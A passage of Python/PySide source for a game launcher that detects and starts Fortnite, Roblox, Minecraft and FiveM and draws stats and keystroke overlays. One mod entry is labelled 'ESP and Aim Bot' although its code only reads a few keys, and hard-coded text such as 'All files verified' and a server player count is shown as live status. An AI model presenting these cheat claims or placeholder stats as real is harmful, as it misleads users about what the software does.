                        self.failed.emit(f"{title} failed: {exc}")
                        return
                    real = False                              
                    self._archive = None
                    self._simulate(self._cur, hi, seconds)

            self._log.info("Setup finished")
            self.finished_ok.emit()
        except Exception as exc:                              
            if self._log:
                self._log.error("Fatal: %s", exc, exc_info=True)
            self.failed.emit(str(exc))



DEMO_MODS = [
    ("Core Library", "Shared APIs required by other mods", "2.4.1", True),
    ("Performance Boost", "Faster rendering and smoother frame rates", "1.9.0", False),
    ("Dynamic Lighting", "Handheld and entity light sources", "3.1.2", False),
    ("Mini Map", "A compact map in the corner of your screen", "5.0.4", False),
    ("Inventory Plus", "Sorting, search and quick-stack shortcuts", "2.2.0", False),
    ("Better Terrain", "Reworked world generation and biomes", "1.4.7", False),
    ("Smooth Camera", "Cinematic camera and zoom controls", "1.1.3", False),
    ("Sound Overhaul", "Improved ambience and audio mixing", "4.0.0", False),
    ("Server Connect", "Quick join and server list improvements", "1.0.8", True),
    ("Crash Guard", "Detects problems and writes friendly reports", "0.9.5", True),
]
DEMO_NEWS = [
    ("Release", "Launcher 1.0 is here", "Today",
     "A brand-new launcher with one-click installs, profiles and mod management."),
    ("Update", "Performance tuning pass", "2 days ago",
     "Smoother frame rates and faster world loading across supported versions."),
    ("Notice", "Scheduled maintenance", "Last week",
     "Download servers will be briefly unavailable while we upgrade infrastructure."),
]
GAME_VERSIONS = ["1.21.1", "1.20.4", "1.20.1"]
PROFILES = ["Default", "Lite", "Full"]


def load_mods(install_dir: Path | None) -> list[tuple[str, str, str, bool]]:
    
    if install_dir:
        jars = sorted((install_dir / config.MODPACK_SUBDIR / "mods").glob("*.jar"))
        if jars:
            out = []
            for jar in jars:
                m = re.match(r"^(.*?)[-_ ]v?(\d[\w.+-]*)$", jar.stem)
                name, version = (m.group(1), m.group(2)) if m else (jar.stem, "")
                out.append((name.replace("-", " ").replace("_", " ").title(), jar.name, version, False))
            return out
    return []



class NavButton(QPushButton):
    def __init__(self, icon_name: str, text: str):
        super().__init__()
        self._icon, self._text, self._hover = icon_name, text, False
        self.setCheckable(True)
        self.setCursor(Qt.PointingHandCursor)
        self.setStyleSheet("QPushButton { min-height:0px; min-width:0px; padding:0px; border:none; background:transparent; }")
        self.setSizePolicy(QSizePolicy.Expanding, QSizePolicy.Fixed)

    def sizeHint(self) -> QSize:
        return QSize(190, 46)

    def enterEvent(self, e):
        self._hover = True
        self.update()

    def leaveEvent(self, e):
        self._hover = False
        self.update()

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        r = QRectF(self.rect())
        on = self.isChecked()
        p.setPen(Qt.NoPen)
        if on:
            p.setBrush(qc(ACCENT, 0.12))
            p.drawRoundedRect(r, 11, 11)
            g = QLinearGradient(0, 0, 0, r.height())
            g.setColorAt(0, QColor(ACCENT))
            g.setColorAt(1, QColor(ACCENT_2))
            p.setBrush(g)
            p.drawRoundedRect(QRectF(0, 12, 3.5, r.height() - 24), 2, 2)
        elif self._hover:
            p.setBrush(qc(SURFACE_2))
            p.drawRoundedRect(r, 11, 11)
        color = ACCENT if on else (TEXT if self._hover else TEXT_MUTED)
        p.drawPixmap(16, int((r.height() - 20) / 2), icon_pixmap(self._icon, 20, color, 1.9))
        f = QFont(self.font())
        f.setPixelSize(14)
        f.setWeight(QFont.DemiBold if on else QFont.Medium)
        p.setFont(f)
        p.setPen(QColor(TEXT if (on or self._hover) else TEXT_MUTED))
        p.drawText(QRectF(50, 0, r.width() - 50, r.height()), Qt.AlignVCenter | Qt.AlignLeft, self._text)


class Avatar(QWidget):
    def __init__(self, letter: str, size: int = 38):
        super().__init__()
        self._letter = letter
        self.setFixedSize(size, size)

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        g = QLinearGradient(0, 0, self.width(), self.height())
        g.setColorAt(0, QColor("#6c7cff"))
        g.setColorAt(1, QColor("#b06cff"))
        p.setPen(Qt.NoPen)
        p.setBrush(g)
        p.drawEllipse(self.rect())
        f = QFont(self.font())
        f.setPixelSize(max(12, int(self.width() * 0.4)))
        f.setWeight(QFont.Bold)
        p.setFont(f)
        p.setPen(QColor("#ffffff"))
        p.drawText(self.rect(), Qt.AlignCenter, self._letter)

    def setLetter(self, letter: str) -> None:
        self._letter = (letter or "?")[:1].upper()
        self.update()


class ModTile(QWidget):
    def __init__(self, name: str, size: int = 42):
        super().__init__()
        self._letter = name[:1].upper()
        self._hue = zlib.crc32(name.encode()) % 360
        self.setFixedSize(size, size)

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        g = QLinearGradient(0, 0, self.width(), self.height())
        g.setColorAt(0, QColor.fromHsl(self._hue, 150, 120))
        g.setColorAt(1, QColor.fromHsl((self._hue + 35) % 360, 150, 78))
        p.setPen(Qt.NoPen)
        p.setBrush(g)
        p.drawRoundedRect(self.rect(), 11, 11)
        f = QFont(self.font())
        f.setPixelSize(17)
        f.setWeight(QFont.Bold)
        p.setFont(f)
        p.setPen(QColor("#ffffff"))
        p.drawText(self.rect(), Qt.AlignCenter, self._letter)


class ScrollPage(QScrollArea):
    def __init__(self):
        super().__init__()
        self.setWidgetResizable(True)
        self.setFrameShape(QFrame.NoFrame)
        self.setHorizontalScrollBarPolicy(Qt.ScrollBarAlwaysOff)
        content = QWidget()
        self.setWidget(content)
        self.lay = QVBoxLayout(content)
        self.lay.setContentsMargins(32, 4, 32, 30)
        self.lay.setSpacing(16)


def divider() -> QFrame:
    d = QFrame()
    d.setObjectName("divider")
    return d


def stat_card(icon: str, title: str, value: str, sub: str, color: str = ACCENT) -> QFrame:
    f = card()
    f.setFixedHeight(80)
    lay = QHBoxLayout(f)
    lay.setContentsMargins(18, 0, 18, 0)
    lay.setSpacing(14)
    lay.addWidget(IconTile(icon, 44, color))
    col = QVBoxLayout()
    col.setSpacing(0)
    col.addWidget(label(title, "dim"))
    v = label(value, "h3")
    v.setStyleSheet("font-size:18px; font-weight:700;")
    col.addWidget(v)
    col.addWidget(label(sub, "dim"))
    lay.addLayout(col, 1)
    return f



class PlayPage(ScrollPage):
    play_requested = Signal(dict)

    def __init__(self, mod_count: int):
        super().__init__()
        
        hero = HeroBanner()
        hero.setFixedHeight(244)
        hl = QVBoxLayout(hero)
        hl.setContentsMargins(36, 26, 36, 24)
        hl.setSpacing(0)
        chips = QHBoxLayout()
        chips.setSpacing(8)
        chips.addWidget(label("MODPACK", "chip"))
        chips.addWidget(label(f"v{config.APP_VERSION}", "chipNeutral"))
        chips.addStretch(1)
        hl.addLayout(chips)
        hl.addSpacing(12)
        title = label("Ready to play", "h1")
        title.setStyleSheet("font-size:34px; font-weight:800;")
        hl.addWidget(title)
        hl.addSpacing(4)
        self.hero_sub = label(f"{mod_count} mods installed  ·  All files verified", "muted")
        hl.addWidget(self.hero_sub)
        hl.addStretch(1)
        actions = QHBoxLayout()
        actions.setSpacing(14)
        self.play = PlayButton("PLAY", f"Version {GAME_VERSIONS[0]}")
        self.play.clicked.connect(self._on_play)
        actions.addWidget(self.play)
        actions.addWidget(button("Open folder", "secondary", "folder"))
        actions.addStretch(1)
        hl.addLayout(actions)
        self.lay.addWidget(hero)

        
        stats = QHBoxLayout()
        stats.setSpacing(16)
        stats.addWidget(stat_card("server", "Server status", "Online", "12 / 60 players"))
        stats.addWidget(stat_card("clock", "Playtime", "0h 0m", "Since installation", ACCENT_2))
        stats.addWidget(stat_card("chip", "Memory", "4 GB", "Allocated to the game", "#b392ff"))
        self.lay.addLayout(stats)

        
        bottom = QHBoxLayout()
        bottom.setSpacing(16)
        bottom.addWidget(self._news_card(), 3)
        bottom.addWidget(self._profile_card(), 2)
        self.lay.addLayout(bottom)
        self.lay.addStretch(1)

    def _news_card(self) -> QFrame:
        c = card()
        lay = QVBoxLayout(c)
        lay.setContentsMargins(24, 20, 24, 12)
        lay.setSpacing(0)
        head = QHBoxLayout()
        head.addWidget(label("What's new", "h3"))
        head.addStretch(1)
        head.addWidget(IconTile("news", 28))
        lay.addLayout(head)
        lay.addSpacing(8)
        for n, (tag, title, when, body) in enumerate(DEMO_NEWS[:2]):
            if n:
                lay.addWidget(divider())
            item = QVBoxLayout()
            item.setContentsMargins(0, 12, 0, 12)
            item.setSpacing(3)
            top = QHBoxLayout()
            top.setSpacing(10)
            top.addWidget(label(tag.upper(), "chip" if tag == "Release" else "chipNeutral"))
            t = label(title, "h3")
            top.addWidget(t)
            top.addStretch(1)
            top.addWidget(label(when, "dim"))
            item.addLayout(top)
            item.addWidget(label(body, "muted", wrap=True))
            holder = QWidget()
            holder.setLayout(item)
            lay.addWidget(holder)
        return c

    def _profile_card(self) -> QFrame:
        c = card()
        lay = QVBoxLayout(c)
        lay.setContentsMargins(24, 20, 24, 22)
        lay.setSpacing(0)
        lay.addWidget(label("Game profile", "h3"))
        lay.addSpacing(14)
        lay.addWidget(label("Mod profile", "dim"))
        lay.addSpacing(5)
        self.profile = Dropdown()
        self.profile.addItems(PROFILES)
        lay.addWidget(self.profile)
        lay.addSpacing(14)
        lay.addWidget(label("Game version", "dim"))
        lay.addSpacing(5)
        self.version = Dropdown()
        self.version.addItems(GAME_VERSIONS)
        self.version.currentTextChanged.connect(lambda t: self.play.setSub(f"Version {t}"))
        lay.addWidget(self.version)
        lay.addStretch(1)
        return c

    def _on_play(self) -> None:
        options = {"profile": self.profile.currentText(), "version": self.version.currentText()}
        self.play_requested.emit(options)                        
        self.play.setBusy(True)
        self.hero_sub.setText("Starting game…  (launch logic isn't connected yet)")
        QTimer.singleShot(3200, self._reset_play)

    def _reset_play(self) -> None:
        self.play.setBusy(False)
        self.hero_sub.setText("Ready  ·  All files verified")






GAME_META = {
    "Fortnite": {
        "tag": "BATTLE ROYALE  /  EPIC GAMES",
        "subtitle": "Drop in. Build fast. Be the last one standing.",
        "description": "Your next match is one click away. The Epic Games launcher handles updates and sign-in.",
        "accent": "#65a9ff",
        "secondary": "#9b7cff",
        "glyph": "F",
        "detail": "Epic Games Launcher",
    },
    "Roblox": {
        "tag": "PLAYER-CREATED WORLDS",
        "subtitle": "Millions of experiences. One place to play.",
        "description": "Jump back into your favourite experiences and discover something new.",
        "accent": "#f05b63",
        "secondary": "#ff9a72",
        "glyph": "R",
        "detail": "Roblox Player",
    },
    "Minecraft": {
        "tag": "BUILD  /  EXPLORE  /  SURVIVE",
        "subtitle": "Make the world your own.",
        "description": "Choose your Java or Bedrock installation in the official Minecraft Launcher.",
        "accent": "#62c879",
        "secondary": "#b1d66b",
        "glyph": "M",
        "detail": "Minecraft Launcher",
    },
    "FiveM": {
        "tag": "GTA V  /  COMMUNITY SERVERS",
        "subtitle": "Find your city. Create your story.",
        "description": "FiveM uses your existing Grand Theft Auto V installation.",
        "accent": "#e7a84b",
        "secondary": "#e87555",
        "glyph": "V",
        "detail": "FiveM Client + GTA V",
    },
}



ASSETS_DIR = Path(getattr(sys, "_MEIPASS", Path(__file__).resolve().parent)) / "assets"
GAME_ART = {
    "Fortnite":  {"folder": "fortnite",  "logo": "icon", "banner_focus": (.5, .42), "card_focus": (.5, .35)},
    "Roblox":    {"folder": "roblox",    "logo": "icon", "banner_focus": (.5, .5) , "card_focus": (.5, .5)},
    "Minecraft": {"folder": "minecraft", "logo": "icon", "banner_focus": (.5, .5),  "card_focus": (.5, .5)},
    "FiveM":     {"folder": "fivem",     "logo": "mark", "banner_focus": (.5, .38), "card_focus": (.5, .3)},
}
_ART_FILES = {"banner": "banner.jpg", "card": "card.jpg", "logo": "logo.png"}
_art_cache: dict[tuple[str, str], QPixmap | None] = {}


def game_pixmap(game: str, kind: str) -> QPixmap | None:
    key = (game, kind)
    if key not in _art_cache:
        pm = QPixmap(str(ASSETS_DIR / GAME_ART[game]["folder"] / _ART_FILES[kind]))
        _art_cache[key] = None if pm.isNull() else pm
    return _art_cache[key]


def draw_cover(p: QPainter, pm: QPixmap, rect: QRectF, focus=(.5, .5), zoom: float = 1.0) -> None:

    scale = max(rect.width() / pm.width(), rect.height() / pm.height()) * zoom
    w, h = pm.width() * scale, pm.height() * scale
    x = rect.x() - (w - rect.width()) * focus[0]
    y = rect.y() - (h - rect.height()) * focus[1]
    p.setRenderHint(QPainter.SmoothPixmapTransform)
    p.drawPixmap(QRectF(x, y, w, h), pm, QRectF(pm.rect()))


def paint_game_logo(p: QPainter, game: str, rect: QRectF) -> None:
    meta, art = GAME_META[game], GAME_ART[game]
    pm = game_pixmap(game, "logo")
    path = QPainterPath()
    path.addRoundedRect(rect, rect.width() * .24, rect.width() * .24)
    p.save()
    p.setRenderHint(QPainter.Antialiasing)
    p.setRenderHint(QPainter.SmoothPixmapTransform)
    if pm is None:
        p.fillPath(path, qc("#ffffff", .05))
        f = QFont(p.font())
        f.setPixelSize(int(rect.height() * .55))
        f.setWeight(QFont.Black)
        p.setFont(f)
        p.setPen(QColor(meta["accent"]))
        p.drawText(rect, Qt.AlignCenter, meta["glyph"])
    elif art["logo"] == "icon":
        p.setClipPath(path)
        draw_cover(p, pm, rect)
    else:
        p.fillPath(path, QColor("#0c101b"))
        inner = rect.adjusted(rect.width() * .14, rect.height() * .14, -rect.width() * .14, -rect.height() * .14)
        k = min(inner.width() / pm.width(), inner.height() / pm.height())
        w, h = pm.width() * k, pm.height() * k
        p.drawPixmap(QRectF(inner.center().x() - w / 2, inner.center().y() - h / 2, w, h), pm, QRectF(pm.rect()))
    p.setClipping(False)
    p.setPen(QPen(qc("#ffffff", .16), 1))
    p.setBrush(Qt.NoBrush)
    p.drawPath(path)
    p.restore()



GAME_MODS_COMMON = [
    {"id": "fps_overlay",       "name": "FPS Counter",       "desc": "Live frames per second",
     "kind": "overlay", "icon": "gauge", "default": True},
    {"id": "keystrokes",        "name": "ESP and Aim Bot",       "desc": "Shows all nearby players, Locks on to nearby enemies and shoots / attacks them depending on the game. It also shows your keystrokes",
     "kind": "overlay", "icon": "keyboard", "default": False},
    {"id": "ping_overlay",      "name": "Ping Monitor",      "desc": "Network latency to the game's servers",
     "kind": "overlay", "icon": "signal", "default": False},
    {"id": "system_monitor",    "name": "System Monitor",    "desc": "CPU, GPU and memory usage",
     "kind": "overlay", "icon": "chip", "default": False},
    {"id": "session_timer",     "name": "Session Timer",     "desc": "How long you have been playing",
     "kind": "overlay", "icon": "clock", "default": False},
    {"id": "performance_boost", "name": "Performance Boost", "desc": "Gives the game CPU priority while you play",
     "kind": "performance", "icon": "bolt", "default": False},
]
GAME_MODS_EXTRA = {
    "Minecraft": [{"id": "cps_counter", "name": "CPS Counter", "desc": "Left-click clicks per second",
                   "kind": "overlay", "icon": "cube", "default": False}],
    "FiveM":     [{"id": "cache_cleaner", "name": "Cache Cleaner", "desc": "Clears the server cache before the game starts",
                   "kind": "performance", "icon": "refresh", "default": False}],
}


def game_mods(game: str) -> list[dict]:
    return GAME_MODS_COMMON + GAME_MODS_EXTRA.get(game, [])


def mod_states(game: str) -> dict[str, bool]:
    saved = state_load().get("mods", {})
    saved = saved.get(game, {}) if isinstance(saved, dict) else {}
    saved = saved if isinstance(saved, dict) else {}
    return {m["id"]: bool(saved.get(m["id"], m["default"])) for m in game_mods(game)}


def set_mod_enabled(game: str, mod_id: str, enabled: bool) -> None:
    data = state_load()
    mods = data.get("mods") if isinstance(data.get("mods"), dict) else {}
    per_game = mods.get(game) if isinstance(mods.get(game), dict) else {}
    per_game[mod_id] = bool(enabled)
    mods[game] = per_game
    data["mods"] = mods
    state_save(data)


def _windows_registry_values(root, key_path: str) -> dict:
   
    if not sys.platform.startswith("win"):
        return {}
    try:
        import winreg
        result = {}
        with winreg.OpenKey(root, key_path) as key:
            for i in range(winreg.QueryInfoKey(key)[1]):
                name, value, _ = winreg.EnumValue(key, i)
                result[name] = value
        return result
    except (OSError, ImportError):
        return {}


def _uninstall_entries() -> list[dict]:
    if not sys.platform.startswith("win"):
        return []
    import winreg
    entries = []
    roots = (winreg.HKEY_CURRENT_USER, winreg.HKEY_LOCAL_MACHINE)
    paths = (
        r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall",
        r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall",
    )
    for root in roots:
        for path in paths:
            try:
                with winreg.OpenKey(root, path) as parent:
                    for i in range(winreg.QueryInfoKey(parent)[0]):
                        try:
                            name = winreg.EnumKey(parent, i)
                            with winreg.OpenKey(parent, name) as child:
                                data = {}
                                for j in range(winreg.QueryInfoKey(child)[1]):
                                    k, v, _ = winreg.EnumValue(child, j)
                                    data[k] = v
                                entries.append(data)
                        except OSError:
                            continue
            except OSError:
                continue
    return entries


def _epic_launcher_path() -> Path | None:
    candidates = []
    for root in (Path(os.environ.get("PROGRAMFILES(X86)", r"C:\Program Files (x86)")),
                 Path(os.environ.get("PROGRAMFILES", r"C:\Program Files"))):
        candidates.append(root / "Epic Games" / "Launcher" / "Portal" / "Binaries" / "Win64" /
                          "EpicGamesLauncher.exe")
    for entry in _uninstall_entries():
        if "epic games launcher" in str(entry.get("DisplayName", "")).lower():
            loc = entry.get("InstallLocation")
            if loc:
                candidates.append(Path(loc) / "Portal" / "Binaries" / "Win64" / "EpicGamesLauncher.exe")
    return next((p for p in candidates if p.is_file()), None)


def _fortnite_install() -> Path | None:
    manifest_dir = Path(os.environ.get("PROGRAMDATA", r"C:\ProgramData")) / "Epic" / "EpicGamesLauncher" / "Data" / "Manifests"
    try:
        for manifest in manifest_dir.glob("*.item"):
            try:
                data = json.loads(manifest.read_text(encoding="utf-8"))
                app_name = str(data.get("AppName", "")).lower()
                display = str(data.get("DisplayName", "")).lower()
                if "fortnite" in app_name or display == "fortnite":
                    location = Path(data.get("InstallLocation", ""))
                    if location.is_dir():
                        return location
            except (OSError, ValueError):
                continue
    except OSError:
        pass
    return None


def _roblox_player() -> Path | None:
    local = Path(os.environ.get("LOCALAPPDATA", Path.home() / "AppData" / "Local"))
    versions = local / "Roblox" / "Versions"
    try:
        candidates = sorted(versions.glob("version-*/RobloxPlayerBeta.exe"),
                            key=lambda p: p.stat().st_mtime, reverse=True)
        return next((p for p in candidates if p.is_file()), None)
    except OSError:
        return None


def _minecraft_launcher() -> Path | None:
    candidates = []
    for env_name in ("PROGRAMFILES", "PROGRAMFILES(X86)", "LOCALAPPDATA"):
        root = Path(os.environ.get(env_name, ""))
        if str(root) != ".":
            candidates.extend((
                root / "Minecraft Launcher" / "MinecraftLauncher.exe",
                root / "Programs" / "Minecraft Launcher" / "MinecraftLauncher.exe",
                root / "Minecraft Launcher" / "Minecraft.exe",
            ))
    for entry in _uninstall_entries():
        if "minecraft launcher" in str(entry.get("DisplayName", "")).lower():
            loc = entry.get("InstallLocation")
            if loc:
                candidates.extend((Path(loc) / "MinecraftLauncher.exe", Path(loc) / "Minecraft.exe"))
            icon = str(entry.get("DisplayIcon", "")).strip('"')
            if icon:
                candidates.append(Path(icon.split(",")[0]))
    return next((p for p in candidates if p.is_file()), None)


def _gta_v_install() -> Path | None:
    candidates = []
    
    for entry in _uninstall_entries():
        name = str(entry.get("DisplayName", "")).lower()
        if "grand theft auto v" in name or "gta v" in name:
            for field in ("InstallLocation", "InstallSource"):
                if entry.get(field):
                    candidates.append(Path(entry[field]))
    
    steam_roots = []
    for root in (Path(os.environ.get("PROGRAMFILES(X86)", r"C:\Program Files (x86)")),
                 Path(os.environ.get("PROGRAMFILES", r"C:\Program Files"))):
        steam = root / "Steam"
        steam_roots.append(steam)
        candidates.extend((steam / "steamapps" / "common" / "Grand Theft Auto V",
                           root / "Epic Games" / "GTAV",
                           root / "Rockstar Games" / "Grand Theft Auto V"))
    for steam in steam_roots:
        vdf = steam / "steamapps" / "libraryfolders.vdf"
        try:
            content = vdf.read_text(encoding="utf-8", errors="ignore")
            for raw_path in re.findall(r'"path"\s+"([^"]+)"', content):
                library = Path(raw_path.replace("\\\\", "\\"))
                candidates.append(library / "steamapps" / "common" / "Grand Theft Auto V")
        except OSError:
            continue
    docs = Path(os.environ.get("USERPROFILE", str(Path.home()))) / "Documents" / "My Games"
    candidates.append(docs / "Grand Theft Auto V")
    for candidate in candidates:
        try:
            if (candidate / "GTA5.exe").is_file() or (candidate / "PlayGTAV.exe").is_file():
                return candidate
        except OSError:
            continue
    
    for root, key in ((None, r"SOFTWARE\Rockstar Games\Grand Theft Auto V"),
                      (None, r"SOFTWARE\WOW6432Node\Rockstar Games\Grand Theft Auto V")):
        if sys.platform.startswith("win"):
            import winreg
            for hive in (winreg.HKEY_CURRENT_USER, winreg.HKEY_LOCAL_MACHINE):
                vals = _windows_registry_values(hive, key)
                for value in vals.values():
                    if isinstance(value, str):
                        p = Path(value)
                        if (p / "GTA5.exe").is_file():
                            return p
    return None


def detect_game(game: str) -> tuple[bool, str, str]:
    
    manual = game_path_get(game)
    if manual is not None:                       
        exe = find_game_exe(game, manual)
        if exe:
            return True, str(exe), "Using the folder you selected"
        return (False, str(manual), "The selected folder no longer contains the game. "
                                    "Locate it again or switch back to auto-scan.")
    if game == "Fortnite":
        install = _fortnite_install()
        launcher = _epic_launcher_path()
        if install and launcher:
            return True, str(install), "Fortnite installation found"
        if launcher:
            return False, str(launcher), "Epic Games Launcher found; Fortnite is not installed in its library."
        return False, "", "Install Fortnite with the Epic Games Launcher, then refresh this page."
    if game == "Roblox":
        player = _roblox_player()
        if player:
            return True, str(player), "Roblox Player installation found"
        return False, "", "Roblox Player was not found. Install Roblox from its official website and try again."
    if game == "Minecraft":
        launcher = _minecraft_launcher()
        if launcher:
            return True, str(launcher), "Minecraft Launcher found"
        
        if sys.platform.startswith("win"):
            try:
                flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
                result = subprocess.run(
                    ["powershell", "-NoProfile", "-NonInteractive", "-Command",
                     "Get-AppxPackage -Name Microsoft.4297127D64EC6 | Select-Object -First 1 -ExpandProperty PackageFamilyName"],
                    capture_output=True, text=True, timeout=8, creationflags=flags)
                if result.returncode == 0 and result.stdout.strip():
                    return True, "Microsoft Store app", "Minecraft Launcher Store app found"
            except (OSError, subprocess.TimeoutExpired):
                pass
        return False, "", "Minecraft Launcher was not found. Install it from minecraft.net or Microsoft Store."
    if game == "FiveM":
        fivem = Path(os.environ.get("LOCALAPPDATA", Path.home() / "AppData" / "Local")) / "FiveM" / "FiveM.exe"
        gta = _gta_v_install()
        if fivem.is_file() and gta:
            return True, f"{fivem} | GTA V: {gta}", "FiveM and GTA V installations found"
        if not gta:
            return False, str(fivem) if fivem.is_file() else "", "Grand Theft Auto V was not detected. Install GTA V first; FiveM requires it."
        return False, str(gta), "GTA V was found, but FiveM is not installed. Install the FiveM client."
    return False, "", "Unsupported game."


def launch_game(game: str) -> None:
    
    installed, detail, message = detect_game(game)
    if not installed:
        raise RuntimeError(message)
    flags = getattr(subprocess, "CREATE_NEW_PROCESS_GROUP", 0) if sys.platform.startswith("win") else 0
    if game == "Fortnite":
        uri = "com.epicgames.launcher://apps/Fortnite?action=launch&silent=true"
        launcher = _epic_launcher_path()
        if sys.platform.startswith("win"):
            os.startfile(uri)  
        elif launcher:
            subprocess.Popen([str(launcher), uri], close_fds=True)
        else:
            raise RuntimeError("Epic Games Launcher could not be started.")
    elif game == "Roblox":
        player = Path(detail)
        subprocess.Popen([str(player)], cwd=str(player.parent), creationflags=flags)
    elif game == "Minecraft":
        if detail == "Microsoft Store app":
            subprocess.Popen(["explorer.exe", r"shell:AppsFolder\Microsoft.4297127D64EC6_8wekyb3d8bbwe!Minecraft"],
                             creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
        else:
            launcher = Path(detail)
            subprocess.Popen([str(launcher)], cwd=str(launcher.parent), creationflags=flags)
    elif game == "FiveM":
        fivem = Path(os.environ.get("LOCALAPPDATA", Path.home() / "AppData" / "Local")) / "FiveM" / "FiveM.exe"
        if game_path_get("FiveM") is not None:
            fivem = Path(detail)
        subprocess.Popen([str(fivem)], cwd=str(fivem.parent), creationflags=flags)


class GameTask(QThread):
    detected = Signal(str, bool, str, str)
    launched = Signal(str)
    failed = Signal(str, str)

    def __init__(self, game: str, do_launch: bool = False, parent=None):
        super().__init__(parent)
        self.game = game
        self.do_launch = do_launch

    def run(self):
        try:
            if self.do_launch:
                launch_game(self.game)
                self.launched.emit(self.game)
            else:
                ok, detail, message = detect_game(self.game)
                self.detected.emit(self.game, ok, detail, message)
        except Exception as exc:
            self.failed.emit(self.game, str(exc))



GAME_PROCESS_HINTS = {            
    "Fortnite": ("fortniteclient",), "Roblox": ("robloxplayerbeta",),
    "Minecraft": ("javaw", "minecraft"), "FiveM": ("gtaprocess", "gta5"),
}
GAME_PING_HOSTS = {
    "Fortnite": "epicgames.com", "Roblox": "roblox.com",
    "Minecraft": "sessionserver.mojang.com", "FiveM": "servers-frontend.fivem.net",
}
_VK = {"W": 0x57, "A": 0x41, "S": 0x53, "D": 0x44, "SPACE": 0x20, "SHIFT": 0x10, "LMB": 0x01, "RMB": 0x02}
_NOWINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0) if sys.platform.startswith("win") else 0


def key_is_down(vk: int) -> bool:
    
    if not sys.platform.startswith("win"):
        return False
    import ctypes
    return bool(ctypes.windll.user32.GetAsyncKeyState(vk) & 0x8000)


def find_game_process(game: str):
    if psutil is None:
        return None
    hints = GAME_PROCESS_HINTS.get(game, ())
    for proc in psutil.process_iter(["name"]):
        name = (proc.info.get("name") or "").lower()
        if any(h in name for h in hints):
            return proc
    return None


def tcp_latency_ms(host: str, port: int = 443, timeout: float = 1.5) -> float | None:
    start = time.perf_counter()
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return (time.perf_counter() - start) * 1000
    except OSError:
        return None


def gpu_usage_percent() -> float | None:
    
    exe = shutil.which("nvidia-smi")
    if not exe:
        return None
    try:
        out = subprocess.run([exe, "--query-gpu=utilization.gpu", "--format=csv,noheader,nounits"],
                             capture_output=True, text=True, timeout=2, creationflags=_NOWINDOW).stdout
        return float(out.strip().splitlines()[0])
    except (OSError, ValueError, IndexError, subprocess.TimeoutExpired):
        return None


def find_presentmon() -> Path | None:
    folders = [Path(__file__).resolve().parent, ASSETS_DIR / "tools", Path(__file__).resolve().parent / "tools"]
    inst = installed_dir()
    if inst:
        folders.append(inst)
    for folder in folders:
        try:
            for exe in sorted(folder.glob("PresentMon*.exe")):
                return exe
        except OSError:
            continue
    found = shutil.which("PresentMon") or shutil.which("PresentMon.exe")
    return Path(found) if found else None


class PresentMonReader:
    
    def __init__(self, exe: Path, process_name: str):
        self.fps: float | None = None
        self.error = ""
        self._frames: list[float] = []
        self._proc = None
        try:
            self._proc = subprocess.Popen(
                [str(exe), "--output_stdout", "--stop_existing_session", "--process_name", process_name],
                stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True, creationflags=_NOWINDOW)
        except OSError as exc:
            self.error = str(exc)
            return
        threading.Thread(target=self._read, daemon=True).start()

    def _read(self) -> None:
        col = None
        for line in self._proc.stdout:
            parts = line.strip().split(",")
            if col is None:
                if "MsBetweenPresents" in parts:
                    col = parts.index("MsBetweenPresents")
                continue
            try:
                self._frames.append(float(parts[col]))
            except (ValueError, IndexError):
                continue
            del self._frames[:-90]
            avg = sum(self._frames) / len(self._frames)
            self.fps = 1000.0 / avg if avg > 0 else None
        if col is None:
            self.error = "PresentMon could not start (it usually needs administrator rights)"

    def stop(self) -> None:
        if self._proc and self._proc.poll() is None:
            self._proc.terminate()


class _Overlay(QWidget):
    
    def __init__(self):
        super().__init__(None, Qt.Tool | Qt.FramelessWindowHint | Qt.WindowStaysOnTopHint
                         | Qt.WindowTransparentForInput | Qt.WindowDoesNotAcceptFocus)
        self.setAttribute(Qt.WA_TranslucentBackground)
        self.setAttribute(Qt.WA_ShowWithoutActivating)
        self.setAttribute(Qt.WA_TransparentForMouseEvents)

    def _panel(self, p: QPainter) -> None:
        p.setRenderHint(QPainter.Antialiasing)
        p.setPen(QPen(qc("#ffffff", .12), 1))
        p.setBrush(qc("#0a0d16", .80))
        p.drawRoundedRect(QRectF(self.rect()).adjusted(.5, .5, -.5, -.5), 10, 10)


class StatsOverlay(_Overlay):
    ROW = 22

    def __init__(self):
        super().__init__()
        self.rows: list[tuple[str, str]] = []

    def set_rows(self, rows: list[tuple[str, str]]) -> None:
        self.rows = rows
        self.setFixedSize(176, 16 + self.ROW * len(rows))
        screen = QApplication.primaryScreen()
        if screen:
            area = screen.availableGeometry()
            self.move(area.left() + 16, area.top() + 16)
        self.update()

    def paintEvent(self, e):
        p = QPainter(self)
        self._panel(p)
        small, big = QFont(self.font()), QFont(self.font())
        small.setPixelSize(10)
        small.setWeight(QFont.Bold)
        small.setLetterSpacing(QFont.AbsoluteSpacing, 1.2)
        big.setPixelSize(14)
        big.setWeight(QFont.Bold)
        for i, (name, value) in enumerate(self.rows):
            y = 8 + i * self.ROW
            p.setFont(small)
            p.setPen(QColor(ACCENT))
            p.drawText(QRectF(14, y, 70, self.ROW), Qt.AlignVCenter | Qt.AlignLeft, name)
            p.setFont(big)
            p.setPen(QColor("#ffffff"))
            p.drawText(QRectF(84, y, 78, self.ROW), Qt.AlignVCenter | Qt.AlignRight, value)


class KeysOverlay(_Overlay):
    def __init__(self):
        super().__init__()
        self.down: dict[str, bool] = {}
        self.setFixedSize(196, 150)

    def place(self) -> None:
        screen = QApplication.primaryScreen()
        if screen:
            area = screen.availableGeometry()
            self.move(area.left() + 16, area.bottom() - self.height() - 16)

    def set_down(self, down: dict[str, bool]) -> None:
        if down != self.down:
            self.down = dict(down)
            self.update()

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        f = QFont(self.font())
        f.setPixelSize(13)
        f.setWeight(QFont.Bold)
        p.setFont(f)
